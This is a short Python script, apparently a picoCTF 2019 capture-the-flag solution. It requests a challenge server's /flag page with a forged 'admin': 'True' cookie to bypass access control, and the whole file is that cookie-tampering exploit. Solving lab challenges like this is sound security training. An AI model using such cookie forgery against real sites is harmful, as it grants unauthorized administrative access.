import requests

session = requests.Session()

cookies = {
    'admin': 'True', 
    'time': '1400'
}

headers = {
    'Connection': 'keep-alive',
    'Upgrade-Insecure-Requests': '1',
    'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/91.0.4472.106 Safari/537.36',
    'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.9',
    'Referer': 'http://2019shell1.picoctf.com:37878/',
    'Accept-Language': 'en-IN,en-GB;q=0.9,en-US;q=0.8,en;q=0.7,mr;q=0.6,pt;q=0.5',
}

response = session.get('http://2019shell1.picoctf.com:37878/flag', headers=headers, cookies=cookies, verify=False)
print(response.text)

session.close()